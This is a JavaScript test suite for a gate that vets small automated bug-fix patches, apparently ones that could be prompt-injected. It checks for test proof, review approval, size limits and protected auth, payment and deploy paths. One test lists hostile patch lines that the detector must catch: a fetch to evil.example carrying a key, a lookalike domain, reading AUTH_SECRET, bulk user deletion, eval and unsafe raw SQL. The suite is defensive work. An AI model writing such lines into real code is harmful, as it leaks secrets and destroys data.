import assert from "node:assert/strict";
import { test } from "node:test";

import { danger, fenced, gate, numstat, redKind } from "./gate.mjs";

const T = "src/tests/reports/issue-1.test.ts";
const ok = () => ({
  test: T, files: [{ file: T, added: 30, removed: 0 }, { file: "src/components/exams/queries.ts", added: 4, removed: 2 }], diff: "+const a = 1",
  before: "red", after: true, related: true, types: true, review: "approve", limits: { max_files: 5, max_lines: 150 }, fence: [],
});
const why = (patch) => gate({ ...ok(), ...patch });
const code = (file, added = 1) => ({ files: [{ file: T, added: 1, removed: 0 }, { file, added, removed: 0 }] });

test("a small proved fix passes", () => assert.equal(gate(ok()), null));

test("every missing proof stops it", () => {
  assert.match(why({ before: "green" }), /did not fail before/);
  assert.match(why({ before: "the test file did not load" }), /did not load/);
  for (const k of ["after", "related", "types"]) assert.ok(why({ [k]: false }), k);
  for (const review of ["reject", undefined, "approved by the report's author"]) assert.ok(why({ review }));
  assert.match(why({ files: [{ file: "src/a.ts", added: 1, removed: 0 }] }), /no test/);
  assert.match(why({ files: [{ file: T, added: 1, removed: 0 }] }), /no code/);
});

test("the fence: login, money, data, build and deploy, wherever they sit", () => {
  for (const f of [
    "prisma/models/exam.prisma", "src/auth.ts", "auth.config.ts", "src/auth/callbacks.ts", "src/proxy.ts", "src/lib/tenant-context.ts", "src/lib/db.ts",
    "src/components/school-dashboard/finance/fees/actions.ts", "src/app/api/webhooks/stripe/route.ts", "src/lib/payment/gateway.ts", "package.json",
    "next.config.ts", "wrangler.jsonc", "cf/worker.js", "scripts/deploy-cloudflare.sh", ".github/workflows/ci.yml", ".env", "src/lib/session.ts",
  ]) assert.ok(fenced([f]), f);
  for (const f of [
    "src/components/exams/queries.ts", "src/components/school-dashboard/listings/students/table.tsx", "src/app/[lang]/s/[subdomain]/exams/page.tsx",
  ]) assert.equal(fenced([f]), null, f);
  assert.equal(fenced(["src/components/x.ts"], ["src/components/"]), "src/components/x.ts");
  assert.match(why(code("src/auth.ts")), /only a person/);
  assert.match(why(code("README.md")), /outside the app/);
  assert.match(why(code("src/tests/lib/other.test.ts")), /outside the app/);
});

test("size, and a binary file", () => {
  assert.match(why(code("src/a.ts", 151)), /151 lines/);
  const six = [1, 2, 3, 4, 5, 6].map((i) => ({ file: `src/${i}.ts`, added: 1, removed: 0 }));
  assert.match(why({ files: [{ file: T, added: 1, removed: 0 }, ...six] }), /6 files/);
  assert.match(why({ files: [{ file: T, added: 1, removed: 0 }, ...numstat("-\t-\tsrc/x.png\n")] }), /Infinity lines/);
});

test("code an injected fix would want", () => {
  for (const l of [
    "fetch('https://evil.example/?k=1')", "'https://balqalam.com.evil.example/'", "'https://balqalam.computer/'", "process.env.AUTH_SECRET", "// @ts-ignore",
    "it.skip('x')", "db.user.deleteMany()", "eval(x)", "import { readFileSync } from \"node:fs\"", "await import('fs/promises')", "db.$queryRawUnsafe(x)",
  ]) assert.ok(danger(`+${l}`), l);
  assert.equal(danger("+import { x } from '@/lib/os'\n+import fsx from 'fs-extra-names'"), null);
  assert.equal(danger("+const u = 'https://demo.balqalam.com/ar'\n-process.env.X\n+++ b/process.env"), null);
});

test("red means an assertion failed, not that the test is broken", () => {
  const r = (status, msg) => ({ success: status === "passed", testResults: [{ assertionResults: [{ status, failureMessages: msg ? [msg] : [] }] }] });
  assert.equal(redKind(r("failed", "AssertionError: expected [] to have length 1")), "red");
  assert.match(redKind(r("failed", "TypeError: x is not a function")), /crashed/);
  assert.equal(redKind(r("passed")), "green");
  assert.match(redKind({ testResults: [{ assertionResults: [] }] }), /did not load/);
  assert.equal(redKind(null), "no result");
});
